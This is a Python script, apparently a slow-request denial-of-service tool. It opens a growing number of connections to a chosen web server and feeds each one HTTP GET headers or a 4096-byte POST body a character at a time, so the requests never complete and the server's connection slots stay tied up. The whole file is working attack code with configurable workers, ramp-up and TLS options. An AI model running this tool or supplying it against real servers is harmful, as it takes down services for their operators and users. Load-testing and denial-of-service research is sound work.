import argparse
import asyncio
import socket
import ssl
import struct

argparser = argparse.ArgumentParser()
argparser.add_argument("host", type=str)
argparser.add_argument("port", type=int)
argparser.add_argument("path", type=str)
argparser.add_argument("--tls", action="store_true")
argparser.add_argument("--rampup", type=int, default=1)
argparser.add_argument("--interval", type=int, default=1)
argparser.add_argument("--workers", type=int, default=10)
argparser.add_argument("--mode", choices=["get", "post"], default="post")
args = argparser.parse_args()

counter_dial = 0


async def start(args):
    await launch(args)


async def launch(args):
    while True:
        for _ in range(args.workers):
            asyncio.create_task(work(args))
        await asyncio.sleep(args.rampup / args.workers)


async def work(args):
    while True:
        await asyncio.sleep(args.rampup)
        writer = await dial(args)
        if writer:
            global counter_dial
            counter_dial += 1
            print(f"Connection: {counter_dial}", flush=True)
            asyncio.create_task(doris(writer, args))


async def dial(args):
    try:
        _, writer = await asyncio.open_connection(args.host, args.port)
    except OSError:
        print("No created…", flush=True)
        return None

    conn = writer.get_extra_info("socket")
    conn.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 128)
    conn.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 128)
    conn.setsockopt(
        socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0)
    )

    if args.tls:
        ctx = ssl.create_default_context()
        try:
            await writer.start_tls(ctx, server_hostname=args.host)
        except (
            ssl.SSLZeroReturnError,
            ConnectionAbortedError,
            ConnectionResetError,
            BrokenPipeError,
        ):
            print("No connection…", flush=True)
            return None

    return writer


async def doris(writer, args):
    global counter_dial
    try:
        for c in makehead(args):
            writer.write(c.encode())
            await writer.drain()
            await asyncio.sleep(0)
    except:
        counter_dial -= 1
        print("Closed", flush=True)
        writer.close()
    while True:
        for buf in makebufs(args):
            try:
                for c in buf:
                    writer.write(c.encode())
                    await writer.drain()
                    await asyncio.sleep(0)
            except:
                counter_dial -= 1
                print("Closed", flush=True)
                writer.close()
                return


def makehead(args):
    if args.mode == "get":
        return f"GET {args.path} HTTP/1.1\r\nHost: {args.host}\r\n"
    else:
        return (
            f"POST {args.path} HTTP/1.1\r\n"
            f"Host: {args.host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 8000\r\n"
        )


def makebufs(args):
    if args.mode == "get":
        return (
            f"Host: {args.host}\r\n",
            "Accept: */*\r\n",
            "Accept-Encoding: gzip, deflate, zstd\r\n",
            "Connection: keep-alive\r\n",
        )
    else:
        return ("A" * 4096,) * 2


try:
    asyncio.run(start(args))
except KeyboardInterrupt:
    print("Finished", flush=True)
